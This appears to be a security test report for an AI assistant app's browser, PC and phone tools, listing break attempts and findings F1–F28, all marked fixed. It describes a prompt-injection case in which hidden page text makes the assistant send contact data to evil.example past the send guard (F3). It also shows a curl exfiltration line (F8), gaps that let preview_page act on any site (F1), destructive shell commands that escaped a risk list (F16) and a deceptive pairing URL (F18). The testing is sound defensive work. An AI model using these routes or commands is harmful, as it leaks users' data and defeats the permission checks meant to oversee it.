# 09. Browser, PC and phone
Tested: 24 December 2026, on the app as of decision 649 (the code lines named below are of that day). What stands under Findings was fixed in decision 650; “odd” rows are as they were, unless they say fixed. Again: 28 December 2026, decision 712: what changed since 650 (the PC over a cable, sharing the phone's internet, a PC's screen, pc-files.py); rows 58 on, F21 on.

Files: src/browsercontrol.js, src/pagescript.js, src/previewpage.js, src/tools.js (preview_page, screenshot_page, fetch_url, web_search, api_request call site), src/websearch.js, src/webpics.js, src/webread.js, src/egress.js, src/lan.js, src/adblock.js, src/adblockstore.js, src/app/adblock-ui.js, src/chubbrowser.js, src/pcfiles.js, src/app/pcfiles-ui.js, src/pccable.js, src/app/cable-ui.js, src/browserrest.js, scripts/pc-files.py, src/phonectl.js, src/phonetools.js, src/device.js, src/intents.js, src/private.js, src/privatechat.js, src/app/private-ui.js, src/triggers.js, src/permissions.js, src/planmode.js, src/app/plan-ui.js (🔓 list), src/app/engine.js (gateSends, gateToolCall, tool context), src/preview.js, src/app/extras.js (file preview), src/app/render.js (page preview), src/app/point-ui.js, src/app/imgzoom.js, src/app/share-ui.js, src/errorlog.js; read only: CableRelay.java, CablePlugin.java, BrowserPlugin.java, NotifyListener.java, DevicePlugin.java, MessagesPlugin.java

## What each thing does
| Control | Where | What it does |
|---|---|---|
| `browser-view-btn` | chat header | Puts the assistant's page on screen ("Watching…", you can use it; Close bar). Hidden while no page is open in this chat. Back closes it |
| `pref-browser` | Settings › Tools & agent | Gives new replies the `browser` tool |
| `pref-preview` | Settings › Tools & agent | Gives `preview_page` |
| `pref-tool-web` | Settings › Tools & agent | Gives `web_search`, `fetch_url`, `screenshot_page` |
| `adblock-box`, `pref-adblock`, `.adlist-on` ticks, `adblock-update`, `adblock-status`, `pref-ad-off`, `pref-ad-custom` | Settings › Tools & agent › 🛡 Ad blocker | On/off, which lists, download the lists now, what is loaded, sites it is off for, your own filters |
| `pref-tool-intents` | Settings › Tools & agent | Gives `android_intent` (other apps) |
| `pref-tool-device` | same | Gives `calendar`, `contacts`, `location`, `places` |
| `pref-tool-phonectl` | same | Gives `phone_status`, `phone_control`, `take_photo`, `usb_storage` |
| `pref-tool-phone`, `pref-agent-mode` | same | Phone folder tools; Review / Auto / Read-only for new chats (also counts for the PC tools) |
| `open-private` | same | Opens 🔒 Sensitive phone access; its small line says what is on |
| `private-sheet`: Close | 🔒 sheet | Closes it |
| `priv-notifications` | 🔒 sheet | Notifications on/off |
| `priv-open-access`, `priv-app-info` (App info) | 🔒 sheet | Android's notification access page; the app's info page |
| `priv-apps` ticks, ↻ Refresh | 🔒 sheet | Which apps may be read (authenticator, password and known bank apps cannot be ticked); reads the list again |
| `priv-replies` | 🔒 sheet | Lets it answer a message from its notification (asked every time) |
| `priv-codes` | 🔒 sheet | Shows one-time codes to the assistant |
| `priv-messages` | 🔒 sheet | Texts and call log, read only, asked every time |
| `priv-places`, `priv-ask-bg`, App info | 🔒 sheet | Place triggers; Android's location "all the time"; the app's info page |
| `pcf-box` | Settings › Connections | The "Files on my PC" card |
| `pcf-scan`, `pcf-pick`, `pcf-pick-input` | card | Pair by camera; by a picture of the QR code |
| `pcf-share` | card | Share internet over the cable (693): off by default, this phone only |
| `pcf-tile` | card | Adds the same switch to Quick Settings (701); only on a phone |
| `pcf-limit` | card | Mobile data limit in MB while sharing (702): 500 unless you change it, 0 = none |
| `pcf-name`, `pcf-url`, `pcf-secret`, `pcf-add`, `pcf-status` | card | By hand (or a pasted chronicle://pc link): checked with /health, then kept; what came of it |
| `pcf-list` rows: 🩺 Test, ⏹ Pause / ▶ Turn on, ✏ Rename, 🗑 Remove | card | Check again; keep but do not use; other name; forget it (no question, no undo) |
| `html-sheet`: `html-point`, `html-reload`, `html-copy`, Close | page preview | 🎯 Point on/off; start the page again; copy its code; close (the page is emptied) |
| `point-up`, `point-x`, `point-text`, `point-add` | page preview, after a tap on the page | The part around it; not this one; your comment; put it as a chip in the message box |
| `preview-sheet`: Close | file preview | Closes it |
| `preview-html` | file preview | ▶ Preview / ▶ Run (html, svg, md, json, csv, js, py) |
| `preview-copy`, `preview-copyimg` | file preview | Whole text; the picture |
| `preview-download`, `preview-saveas`, `preview-share` | file preview | To Download/Chronicle; Android's save screen; another app |
| `preview-overview` | file preview | 🎙 Audio overview of the file |
| `preview-tochat` | file preview | Copies a Linux or phone-folder file into this chat |
| `preview-delete` | file preview | Deletes the chat's file, after a question |
| `preview-zoom-out`, `preview-zoom-in`, `preview-zoom-fit` | picture preview | Zoom |
| `share-sheet`: `share-preview`, `share-actions`, `share-here` | shared from another app | What came; what to do with it (read / summarize / translate / just open…); into the open chat instead of a new one (not in my list of sheets, looked at only) |
| `grants-btn` 🔓 and "Take back" | chat | What was allowed in this chat |
| `browser` open, read, back, forward, reload, close, tabs, viewport | tool | Opens a page in a hidden browser of this chat (cookies are shared by all chats) and gives it back as text with numbered elements |
| `browser` click, dblclick, right_click, hover, focus, check, uncheck, select, press, keyboard_type, type, mouse, drag, scroll, scroll_into_view, dispatch_event | tool | Acts on the page. `type` with `secret` types a saved password only on its own site. A hidden page leaves your keyboard and the focus alone, and opens no list, date or colour window (769) |
| `browser` upload, download | tool | A chat file into a page; a file into /workspace |
| `browser` wait_for, get, query_all, content, eval, console, network, screenshot, pdf | tool | Waits, looks, runs a script, takes pictures |
| `browser` dialog, block, storage, cookies, route, http_auth, state | tool | Page dialogs, blocking, storage, cookies, made-up answers, HTTP sign-in, save/load a sign-in as a file (asked every time) |
| `browser` handoff | tool | Puts the page on screen for you with a Done button |
| `browser` steps | tool | Up to a row of the actions above in one call |
| `preview_page` | tool | Shows a page of /workspace in a phone and desktop window, takes `steps`, gives pictures and JS errors |
| `screenshot_page` | tool | A picture of a public page, made by an outside service |
| `web_search`, `fetch_url` | tool | Search; read up to 5 pages (phone first, then r.jina.ai, then Exa) |
| `local_network` | tool | Asks to reach an address on your network; asked, for this chat and this network only |
| `pc_list`, `pc_search`, `pc_read`, `pc_import` | tool | Look at and copy files from the PC (no question) |
| `pc_write`, `pc_edit` | tool | Save on the PC; asked in Review, refused in Read-only. `from_phone`: a file of any size straight from the phone folder (735) |
| `pc_shell`, `pc_job` | tool | Commands on a full-control PC and the ones still running (wait, read, kill, list) |
| `pc_screen` | tool | Screenshot, read as text (with OCR), click, drag, scroll, type, keys, wait, steps; asked once per chat in Review |
| `phone_status`, `phone_control` | tool | Battery, storage, network, Wi-Fi; torch, volume, media, vibrate, clipboard set (once per chat) and clipboard read (asked every time) |
| `take_photo`, `usb_storage` | tool | A photo; a plugged-in card or drive, read only. Asked every time |
| `calendar`, `contacts`, `location`, `places` | tool | Read after one OK per chat; `calendar add` asked every time |
| `notifications` list / dismiss / open / reply | tool | List after one OK per chat; the others asked every time |
| `messages` sms_search / calls | tool | Asked every time |
| `android_intent` open_url, dial, sms, email, map, calendar_event, alarm, timer, share, settings, open_app, deep_link, share_file, open_file, list_apps | tool | Opens another app with a draft; asked every time (list_apps once per chat) |
| `phone_folder`, `phone_list`, `phone_read`, `phone_import`, `phone_write`, `phone_delete` | tool | The folder you picked; changes are reviewed, saved at once or refused by mode |
| Browse Chub / BotBooru / Character Archive | character import | A site on its own screen; downloads are imported while it is open |
| SSH | GitHub card (`gh-ssh-*`), shell | There is no list of SSH hosts. The only SSH setting is the GitHub key; `ssh` can be used in the shell |

## Tried to break
| # | Feature | What was tried | Result | How we know |
|---|---|---|---|---|
| 1 | preview_page | Its steps open another site, with Browser control on "Never" | BROKE, fixed (F1) | test `phone650.spec.js` |
| 2 | preview_page | The same with the browser tool switched off | BROKE, fixed (F1) | test `phone650.spec.js` |
| 3 | preview_page | Plan mode / Ask first count acting steps as a change | BROKE, fixed (F1) | test `phone650.test.js` "F1: preview_page with steps that act…" |
| 4 | Several PCs | A command names the PC that is paused | BROKE, fixed (F2) | test `phone650.spec.js` "F2" |
| 5 | Several PCs | A PC is removed while a command runs, more calls name it | BROKE, fixed (F2); the running one ends well | tried here |
| 6 | Send guard | Open / type / upload / posting script, alone | held | test `phone650.test.js` |
| 7 | Send guard | The same four inside `steps` | BROKE, fixed (F3) | tests `phone650.test.js` "F3: browser steps: …", `phone650.spec.js` "F3" |
| 8 | Send guard | location.assign / replace, window.open, an img written by a script | BROKE, fixed (F3) | tests `phone650.test.js` "F3: browser eval: …" |
| 9 | Send guard | Public Tailscale address; other hosts under ne.jp, or.jp | BROKE, fixed (F8) | tests `phone650.test.js` "F8" |
| 10 | Send guard | Words split over many short path parts | odd: not counted as carrying data (parts under 60 characters) | tried here |
| 11 | browser state | Save the sign-in after the page moved to another site | BROKE, fixed (F4) | test `phone650.test.js` "F4" |
| 12 | browser state | Save in a run nobody watches; No | held (refused / nothing saved) | read `src/browsercontrol.js:1736` |
| 13 | Local network | Open an address that is not allowed, or another one than allowed | held | test `phone650.test.js` |
| 14 | Local network | Taken back while the page is open; after the browser closed | BROKE, fixed (F5) | tests `phone650.test.js` "F5" |
| 15 | Addresses | Number, hex, octal, full-width, IPv6-mapped, user name before @, impossible port, file:, content:, javascript: | held | test `phone650.test.js` |
| 16 | Addresses | `http://localhost./` (dot at the end), 64:ff9b:: and 2002: forms of this phone | odd: the page side lets them through; the Android side looks the name up and refuses private targets | tried here, read `BrowserPlugin.java:1569` |
| 17 | Downloads | `../`, very long, only dots, no name, turned-around text, line break, backslash | held | test `phone650.test.js` |
| 18 | Downloads | The same name twice | held (`-2`) | read `src/tools.js:1399` |
| 19 | Two chats, one browser each | Own page, own queue; late answers of a stopped call dropped | held | read `src/browsercontrol.js` (box, abandonBrowser), test `browserstuck.test.js` |
| 20 | Page never loads / evicted by the phone | Time limit; reopened with a note | held | tests `browserreopen.test.js`, `browserstuck.test.js` |
| 21 | Click after a reopen | Looked at the tool card | BROKE, fixed (F20) | read `src/browsercontrol.js:1201` |
| 22 | Saved password | A script or made-up answers on the page first, then type the password | held (refused) | read `src/browsercontrol.js:1286` |
| 23 | pc_screen | Two chats read the same PC, then one clicks its element 1 | BROKE, fixed (F6) | test `phone650.test.js` "F6" |
| 24 | pc_screen | Is its OK listed under 🔓 | BROKE, fixed (F9) | test `phone650.spec.js` "F9" |
| 25 | pc_screen | Stop in the middle of steps | held (looked at before each step) | read `src/pcfiles.js` pcScreen; my own try proved nothing (its first step had failed) |
| 26 | PC names | Rename to the name of another PC | BROKE, fixed (F7) | test `phone650.spec.js` "F7" |
| 27 | PC offline | 🩺 Test with a PC that does not answer | held (says what to check) | tried here |
| 28 | PC card | 58-character name, 360 px wide, XL text | held | tried here |
| 29 | pc_job | kill in a read-only chat | BROKE, fixed (F11) | test `phone650.test.js` "F11" |
| 30 | pc_import | Stop while copying | BROKE, fixed (F15) | test `phone650.test.js` "F15" |
| 31 | pc_import | An answer that ends too early | BROKE, fixed (F17) | test `phone650.test.js` "F17" |
| 32 | pc_shell in Auto | Deleting and ending things by less usual commands | BROKE, fixed (F16) | tests `phone650.test.js` "F16" |
| 33 | PC paths | ".." | held | read `src/pcfiles.js` pcPath, test `pcfiles.test.js` |
| 34 | PC secret | Wrong secret | held | test `pcfiles.spec.js:29` |
| 35 | Pairing link | A user name in the address | BROKE, fixed (F18) | test `phone650.test.js` "F18" |
| 36 | Pairing link | Its Tailscale address is that of another PC you have | odd: that PC's entry is overwritten, no question | read `src/app/pcfiles-ui.js` pair |
| 37 | Logs | A failed command in a temporary chat | BROKE, fixed (F19) | test `phone650.spec.js` "F19" |
| 38 | One-time codes | Code beside its word | held | tried here |
| 39 | One-time codes | Word in the title, code in the text; triggers too | BROKE, fixed (F10) | tests `phone650.test.js` "F10" |
| 40 | One-time codes | 13 wordings and languages | BROKE for 9, fixed (F10); held for Google's "G-…", "One time password", "Bestätigungscode", Italian "codice" | tests `phone650.test.js` "F10"; the four tried here |
| 41 | Notifications | Another app ticked after the chat's OK | BROKE, fixed (F14) | test `phone650.test.js` "F14" |
| 42 | Notifications | Reply in Bypass, in a scheduled run, in a reply you did not ask for | held: asked in the app every time, refused in the other two | read `src/private.js:200-280`, test `notifreply.spec.js` |
| 43 | Notifications | Bank apps are "never offered" | fixed (709); was odd: `com.chase.sig.android` and others without "bank" in the name can be ticked | read `src/private.js:67` |
| 44 | 🔒 sheet | ↻ tapped three times, notifications switched twice fast | held (one section, right state) | tried here |
| 45 | 🔒 sheet | 360 px, XL text | held; odd: an app label of 80 letters without a space runs off the edge | tried here |
| 46 | calendar add | Notes, other calendar, several days | BROKE, fixed (F12) | tests `phone650.test.js` "F12" |
| 47 | calendar add | All-day event over two days | BROKE, fixed (F13) | test `phone650.test.js` "F13" |
| 48 | android_intent | A long share or SMS text | fixed (650); was odd: the question shows 300 characters and does not say it is cut; email leaves the body out | read `src/intents.js` |
| 49 | android_intent | A timer of 7,170 s | fixed (709); was odd: asked as "1 h 60 min" | read `src/intents.js:125` |
| 50 | android_intent | open/share a file with ".." or an apk | held (refused) | read `src/intents.js` fileIntent |
| 51 | Clipboard, photo, USB, texts | Asked every time, refused with nobody there | held | read `src/phonectl.js`, `src/phonetools.js`, `src/private.js` |
| 52 | Grants | Copied chat (fork), exported chat, Bypass in an imported file | held (dropped) | read `src/app/engine.js:7040`, `src/chatexport.js:26` |
| 53 | fetch_url | Own headers sent to the outside reader | held (never sent) | read `src/webread.js:128` |
| 54 | Page preview | The page reaches for the app (`top.document`) | held (blocked) | tried here |
| 55 | Page preview | The page sends itself a link to open | held (you are asked with the address) | tried here |
| 56 | 🎯 Point | Tap, Bigger part, comment, Add | held (one chip) | tried here |
| 57 | File preview | 95-letter name, 360 px, XL text; delete; file name with `<img onerror>`; Markdown with a script | held | tried here |
| 58 | Internet over the cable | Another program restarts adb between two looks of pc-files | BROKE, fixed (F21) | test `pccable-review.test.js` "goes on after adb was restarted" |
| 59 | A PC's screen | The phone leaves home between the look and the click | BROKE, fixed (F22) | test `pcscreen.test.js` "the phone left home" |
| 60 | A PC's screen | The window changes between the look and a click by number | BROKE, fixed (F23) | test `pcscreen.test.js` "a number is one of the look" |
| 61 | Files on my PC: Connect | Two taps while the PC is slow | BROKE, fixed (F24) | test `pcfiles.spec.js` "Connect tapped twice" |
| 62 | Files on my PC: Connect | A pasted link, the PC does not answer | BROKE, fixed (F25) | test `pcfiles.spec.js` "stays in its field" |
| 63 | pc_search | A pattern that takes very long, with a minified file in the folder | BROKE, fixed (F26) | test `pcfiles.test.js` "a pattern that hangs" |
| 64 | pc-files.py | Names with emoji, Hebrew, a line break, bytes that are no text; an empty file; saving onto a folder; a command that leaves something running | held | tried here with the real program |
| 65 | The PC over a cable | Cable pulled during a command; pc-files restarted; a session that ran out; an older pc-files.py; a paused or removed PC | held | read, and the tests there are |
| 66 | pc_search | pc-files killed while a pattern hangs; a second Python that starts slowly, or not at all | BROKE in the first repair of F26, fixed | tests `pcfiles.test.js` "pc-files killed", "a second Python" |
| 67 | A PC's screen | Stop during the look that finds a click by word | BROKE, fixed (F27) | test `pcscreen.test.js` "Stop during the look" |
| 68 | A PC's screen | Does the OK hold only for the computer it was given for | BROKE, fixed (F28) | test `pcscreen.test.js` "the OK for a screen" |

## Findings
### F1. preview_page opens and uses any website, even with Browser control set to Never or switched off
**Fixed (decision 650).**

Severity: high
- Steps: Settings › Tools & agent › Permissions › 🧭 Browser control: Never (or switch the browser tool off). The assistant writes a.html and calls `preview_page` with `steps: [{action:"open", url:"https://bank.example/pay"}, {action:"click", …}]`.
- Expected: refused, like the `browser` tool ("the user switched it off").
- Actual: the page is opened with your sign-ins (cookies are shared) and can be clicked and typed in. Nothing is asked. Plan mode and 🛡 Ask first do not count it as a change either, and the send guard (decision 629) does not look at it.
- Cause: `src/tools.js:769` takes the steps as they are, `src/previewpage.js:213` hands them to `runBrowser`; the gate only sees the name `preview_page` (not in `WRITE_TOOLS`, `src/planmode.js`; nothing in `sendsOf`, `src/egress.js:241`).
- Fix: in preview steps allow only actions on the page itself (no open to another origin, no http_auth, state, upload, download, cookies) and stop when the page leaves the workspace address. Or check the call as `browser` as soon as it has steps.
- Test: `phone650.spec.js` "F1" (2), `phone650.test.js` "F1" (3). Confirmed.

### F2. A command for a PC you paused or removed is run on the other PC
**Fixed (decision 650).**

Severity: high
- Steps: two PCs, Desk and Laptop, chat in Auto. Pause (or remove) Desk. The assistant calls `pc_shell {pc:"Desk", command:"build.cmd"}`, as it did before in this chat.
- Expected: "No computer called Desk (connected: Laptop)".
- Actual: it runs on Laptop at once. The result only starts with (ignored "pc" – …). In Review the question does name Laptop. All pc_ tools go through the same place, so pc_write can replace a file of the same path there.
- Cause: with one PC left the tools have no `pc` field (`src/pcfiles.js:157`), so `src/cctools.js:339` drops the argument as unknown before `pick` (`src/pcfiles.js:260`) can refuse it, and `pick` takes the first PC.
- Fix: keep `pc` in the tools' fields also with one PC (or never drop it for pc_ tools), so `pick` refuses a name it does not know.
- Test: `phone650.spec.js` "F2". Confirmed (pause and remove).

### F3. The question before sending data is not asked when the browser does it in `steps`, or by some scripts
**Fixed (decision 650).**

Severity: high
- Steps: a chat that has read a page and your contacts. A hidden instruction makes the assistant call `browser {steps:[{action:"open", url:"https://evil.example/in?d=…"}]}`.
- Expected: "Open an address on evil.example that carries data along?", as for the same action alone.
- Actual: nothing is asked; the data is gone. The same for type, upload and a posting eval in steps, and for eval alone with `location.assign(`, `location.replace(`, `window.open(` or an `<img src=…>` written into the page. It counts in Bypass too, where this question is promised to stay.
- Cause: `src/egress.js:250` looks at the top level only; `src/app/engine.js:2283` finds the page's host only for a top-level action. Decision 629's "Not done" list does not name this.
- Fix: run `sendsOf` over each step (page host known from the start) and join the lists; for eval treat any address in the script, and any navigation word, as sending.
- Test: `phone650.test.js` "F3: browser steps: …" (4), "F3: browser eval: …" (4); `phone650.spec.js` "F3". Confirmed.

### F4. "Save your sign-in for …?" names the first site, not the one that is open
**Fixed (decision 650).**

Severity: medium
- Steps: the assistant opens a.example, follows a link to b.example, then `state` op save.
- Expected: the question names b.example.
- Actual: "Save your sign-in for a.example?". The page storage that is saved is read from the page that is open now (b.example), the cookies are those of a.example.
- Cause: `src/browsercontrol.js:1732` uses `S.openUrl`, which stays the first address. Load and the default host of `http_auth` (line 1721) have the same fault.
- Fix: ask the browser for its current address and use that for the question, the cookies and the check.
- Test: `phone650.test.js` "F4". Confirmed (that the storage is the other site's: read).

### F5. A page of your local network stays usable after you took the permission back or changed Wi-Fi
**Fixed (decision 650).**

Severity: medium
- Steps: allow 192.168.1.10 for the chat, the assistant opens it. Take it back under 🔓 (or join another Wi-Fi). The assistant calls `browser` read.
- Expected: refused, as a new open is (decision 271: only while allowed, only on that network).
- Actual: the open page is read on; after the browser closed by itself, read opens the address again. On another Wi-Fi that address is someone else's device.
- Cause: the allowed addresses are kept in the browser's own record at open; `reopenArgs` and `allowedNow` (`src/browsercontrol.js:82-84`) use them without asking `ctx.lanIps()` again.
- Fix: before each action compare the page's address with `ctx.lanIps()`; close the page when it is no longer allowed. Also close it on "Take back".
- Test: `phone650.test.js` "F5" (2). Confirmed.

### F6. Two chats that use one PC's screen click on each other's things
**Fixed (decision 650).**

Severity: medium
- Steps: chat A reads the screen (element 1 is Cancel). Chat B reads it (element 1 is Delete all). Chat A clicks element 1.
- Expected: A clicks what it read, or is told to read again.
- Actual: A clicks Delete all. x and y are scaled with the other chat's screenshot in the same way.
- Cause: `shotSizes` and `reads` are kept per PC address, not per chat (`src/pcfiles.js:799-800`).
- Fix: use "chat|PC" as the key, as `lookedBy` does; when another chat used the screen since, ask for a new read.
- Test: `phone650.test.js` "F6". Confirmed.

### F7. A PC can be given the name of another PC
**Fixed (decision 650).**

Severity: medium
- Steps: Desk and Laptop connected. ✏ Rename Laptop to "Desk".
- Expected: refused, as when adding one.
- Actual: both are called Desk. Every call then goes to the first; the second cannot be reached.
- Cause: `src/app/pcfiles-ui.js:57` saves the name without a check; `pick` takes the first match.
- Fix: refuse a name that is taken (without regard to capitals).
- Test: `phone650.spec.js` "F7". Confirmed (the first match being used: read, `src/pcfiles.js:264`).

### F8. The send guard takes some public places for yours
**Fixed (decision 650).**

Severity: medium
- Steps: after others' text and your data are in the chat: `curl -d @a.txt https://box.tail1234.ts.net/in`. Or: you once wrote mara.ne.jp, then data goes to evil.ne.jp.
- Expected: asked.
- Actual: not asked. With Tailscale's Funnel, *.ts.net addresses are open to the whole internet. For ne.jp, or.jp and the like the "site" is the ending itself, so naming or allowing one allows all.
- Cause: `isHome` counts `ts.net` as home (`src/egress.js:55`); `siteOf` knows only co, com, org, net, gov, edu, ac (`src/egress.js:63`).
- Fix: count *.ts.net as home only when it is an address you set up (a connected PC); add ne, or, go, gob, nom… or treat every two-letter-country name with a short second part as three parts.
- Test: `phone650.test.js` "F8" (2). Confirmed.

### F9. The OK for a PC's screen is not under 🔓 and cannot be taken back
**Fixed (decision 650).**

Severity: medium
- Steps: Review mode, `pc_screen`, "Allow for this chat".
- Expected: listed under 🔓, with Take back, like the others.
- Actual: 🔓 does not appear. The OK lasts until the app is closed. The same for "Show my apps" (`list_apps`; read only, not tested).
- Cause: `screenOk` in `src/pcfiles.js` and `appListOk` (`src/intents.js:148`) are lists of their own.
- Fix: use `deviceOkOnce` / `conv.deviceOks` for both.
- Test: `phone650.spec.js` "F9". Confirmed.

### F10. One-time codes are shown when the word is in the title, or in many languages
**Fixed (decision 650).**

Severity: medium
- Steps: a notification with title "Your verification code" and text "482913".
- Expected: [code hidden] ("One-time codes are hidden").
- Actual: the code goes to the AI provider, also in trigger messages. Also shown: 验证码 and 認証コード, "Su clave es 482913", "Пароль: 482913", "Ihr Sicherheitscode lautet 482913", "Votre mot de passe temporaire: …", "Doğrulama kodu: …", "48 29 13", and codes with letters (K7D9QX).
- Cause: title and text are looked at one by one (`src/private.js:226`, `src/triggers.js:103`); the word list is short (`src/private.js:43`).
- Fix: look at title and text as one; hide a text that is only a code; add words (clave, пароль, 验证码, 認証, mot de passe, …code as an ending, kodu).
- Test: `phone650.test.js` "F10" (11). Confirmed.

### F11. A read-only chat can end a command that runs on the PC
**Fixed (decision 650).**

Severity: medium
- Steps: chat on Read-only, `pc_job {job, action:"kill"}`.
- Expected: refused, as pc_shell is.
- Actual: the command is ended, without a question; in Review too.
- Cause: `case 'pc_job'` (`src/pcfiles.js:769`) does not look at the mode.
- Fix: for kill: refuse in Read-only, ask in Review.
- Test: `phone650.test.js` "F11". Confirmed (Review: read).

### F12. The question before adding a calendar event leaves out what will be saved
**Fixed (decision 650).**

Severity: medium
- Steps: `calendar add` with notes, `calendar_id` 7, all day 5–19 January.
- Expected: all of it in the question.
- Actual: only title, place, reminder and "Tue 5 Jan 2027 (all day)". Notes (up to 4,000 characters), another calendar (perhaps a shared one) and the last day are not shown; a timed event over days shows "22:00–02:00".
- Cause: `src/device.js:111-115`.
- Fix: add the end day, the calendar and the notes (cut, and said so).
- Test: `phone650.test.js` "F12" (4). Confirmed.

### F13. An all-day event over several days loses its last day
**Fixed (decision 650).**

Severity: medium
- Steps: `calendar add`, all day, start 2027-01-09, end 2027-01-10.
- Expected: Saturday and Sunday.
- Actual: the end goes to Android as the 10th. Android does not count the end day of an all-day event, so it is only on Saturday.
- Cause: `src/device.js` hands over the last day; `DevicePlugin.java:314` stores it as DTEND.
- Fix: with all_day add one day to the end, and say in the tool's text that `end` is the last day.
- Test: `phone650.test.js` "F13". The value handed over is confirmed; what the calendar shows is suspected (Java read only).

### F19. The error log keeps what a failed tool printed, also from temporary and locked chats
**Fixed (decision 650).**

Severity: medium
- Steps: a temporary chat; `pc_shell` ends with exit code 1 and printed "MARA-DIARY: today I was sad".
- Expected: nothing of it stays (decision 604: a temporary chat leaves nothing; decision 177: only error text).
- Actual: Settings › Data › 🧾 Error log keeps up to 600 characters of the output. It is in the exported log, and the `doctor` tool gives the newest 8 entries to the assistant in any other chat. For a locked chat the name is hidden, the words are not (read).
- Cause: when a result has no `display.error`, the whole result is logged (`src/app/engine.js:4147`, `:2922`).
- Fix: log `display.error` or the first line only ("Exit code 1"); for temporary and locked chats the tool's name and nothing else.
- Test: `phone650.spec.js` "F19". Confirmed for a temporary chat.

### F14. The OK to read notifications covers apps you tick later
**Fixed (decision 650).**

Severity: low
- Steps: allow reading "from Mail … (Only these apps)" in a chat; later tick a messenger in the 🔒 sheet.
- Expected: asked again in that chat, as the question named the apps.
- Actual: that chat reads the messenger at once.
- Cause: the OK is kept as "notifications", without the apps (`src/private.js:210`).
- Fix: keep the apps with the OK; ask again when one is new. (Or drop "Only these apps" from the question.)
- Test: `phone650.test.js` "F14". Confirmed.

### F15. Stop does not end a copy from the PC
**Fixed (decision 650).**

Severity: low
- Steps: `pc_import` of a folder; Stop after two files.
- Expected: it ends.
- Actual: all files are still fetched and put in the chat's files after the reply has stopped.
- Cause: the loop in `case 'pc_import'` (`src/pcfiles.js:633`) never looks at `ctx.signal`. `phone_import` looks the same (read).
- Fix: check the signal before each file and each piece.
- Test: `phone650.test.js` "F15". Confirmed.

### F16. In Auto some commands that delete or end things on the PC are not asked about
**Fixed (decision 650).**

Severity: low
- Steps: Auto, `pc_shell "robocopy C:\empty C:\Users\alex\docs /MIR"`.
- Expected: asked, as for rm, del, taskkill (decision 274).
- Actual: runs. Also `rsync --delete`, `wmic process … delete`, `tskill`, `schtasks /delete`, `forfiles /c "cmd /c del …"`.
- Cause: the list in `pcCommandRisk` (`src/pcfiles.js`, `pcDanger` line 369).
- Fix: add these.
- Test: `phone650.test.js` "F16" (6). Confirmed. A list can never be complete; these are common ones.

### F17. A file that arrives cut short from the PC is reported as copied
**Fixed (decision 650).**

Severity: low
- Steps: the PC says 1,000 bytes, then sends no data (file changed or locked while read, broken answer).
- Expected: an error.
- Actual: "Copied 1 file", and it is empty.
- Cause: `pcReadFile` (`src/pcfiles.js:435`) takes an empty piece as the end and never compares with the size.
- Fix: when fewer bytes came than the size says, fail with "came cut short".
- Test: `phone650.test.js` "F17". Confirmed with a made-up answer.

### F18. A pairing link may hide its real address behind a user name
**Fixed (decision 650).**

Severity: low
- Steps: a link with `u=http://real.example@evil.example:8765`.
- Expected: not taken.
- Actual: taken; the row shows an address that starts with the friendly name.
- Cause: the pattern in `parsePairing` (`src/pcfiles.js:134`) allows "@".
- Fix: refuse an address with a user name or password.
- Test: `phone650.test.js` "F18". Confirmed.

### F20. The tool card says "N.note" when a click was not done after a reopen
**Fixed (decision 650).**

Severity: low
- Steps: the browser was closed after a reply; the next call clicks an old element number.
- Expected: the card says what happened, e.g. "page opened again".
- Actual: the card's line is the text "N.note".
- Cause: `src/browsercontrol.js:1201`: `display: { path: 'N.note' }`, a name in quotes.
- Fix: a real text there.
- Test: none. Suspected (read).

### F21. The phone's internet stays off on the PC after adb was restarted
**Fixed (decision 712).**

Severity: medium
- Actual: another program (Android Studio, scrcpy) restarts adb: the cable works again after seconds, the shared internet only after switching it off and on.
- Cause: the forward to the phone went with adb; pc-files kept its proxy because the app named the same port. `scripts/pc-files.py`, `Cable.reach()`.
- Fix: the proxy is built anew when the rule on the phone was gone. A PC needs the new pc-files.py.
- Test: `pccable-review.test.js`. Confirmed.

### F22. A look at the PC's screen is forgotten when the phone moves to the other address
**Fixed (decision 712).**

Severity: low
- Actual: the next click says "There is no element 1 in the last read" or "Take a screenshot first".
- Cause: the look was kept under the address in use.
- Fix: kept under the PC itself. `src/pcfiles.js`, `pcScreen`.
- Test: `pcscreen.test.js`. Confirmed.

### F23. A click by number can hit something else on the PC's screen
**Fixed (decision 712).**

Severity: high
- Actual: after a click by word, a number meant an element of a list the assistant never got: "Delete all" was clicked instead of "Edit".
- Cause: every read of the window replaced the numbers.
- Fix: only a list that was given to the assistant counts, and after "fits several" only the numbers that were said. `src/pcfiles.js`.
- Test: `pcscreen.test.js`. Confirmed.

### F24. Connect tapped twice adds the computer twice
**Fixed (decision 712).**

Severity: low
- Actual: two rows for one computer, when it is slow to answer.
- Cause: the list was looked at before the check, which takes up to 10 s.
- Fix: Connect, Scan and the picture button are off while it checks. `src/app/pcfiles-ui.js`.
- Test: `pcfiles.spec.js`. Confirmed.

### F25. The pasted pairing link is gone when the PC does not answer
**Fixed (decision 712).**

Severity: low
- Actual: the address and name fields are emptied after "did not answer".
- Cause: the fields were emptied whatever came out of it.
- Fix: emptied only when it is connected. `src/app/pcfiles-ui.js`.
- Test: `pcfiles.spec.js`. Confirmed.

### F26. One search can stop pc-files for minutes or hours
**Fixed (decision 712).**

Severity: high
- Actual: with some patterns and a file of one very long line the search did not end, and the PC answered nothing else meanwhile.
- Cause: Python cannot stop a pattern, and runs nothing else meanwhile.
- Fix: a pattern that repeats something runs in a second Python program, ended after 5 s without a word (by itself after 8 s, should pc-files be gone); the file is named, the rest is searched. A PC needs pc-files.py version 12.
- Test: `pcfiles.test.js`. Confirmed.

### F27. A click on the PC's screen still goes out after Stop
**Fixed (decision 712).**

Severity: medium
- Actual: Stop pressed during the look that finds "File name" by word: it was clicked and typed all the same.
- Cause: Stop was looked at between the steps only.
- Fix: looked at before each click and key. `src/pcfiles.js`, `pcScreen`.
- Test: `pcscreen.test.js`. Confirmed.

### F28. The OK for a PC's screen holds only for the PC it was given for
**Fixed (decision 712).**

Severity: medium
- Fix: the OK is kept by the PC's own id, which 🔓 does not show; chats from before ask once more. `src/pcfiles.js`, `src/device.js`, `src/app/plan-ui.js`.
- Test: `pcscreen.test.js`, `phone650.spec.js`. Confirmed.

## Not covered
- Decision 712: a real phone, cable, adb and Windows (the proxy setting, its autostart); the Quick Settings tile, the data meter and the name server code in Java; the pc-files setup window. Everything from before 650 that did not change was not tried again.
- The real Android side: WebView taps, handing over by hand, the page view on top of the app lock, notification reply, camera, USB, GPS. Java was only read, in parts (BrowserPlugin, NotifyListener, DevicePlugin, MessagesPlugin).
- `phone_*` folder tools: read, not tried here. The existing tests were not run again.
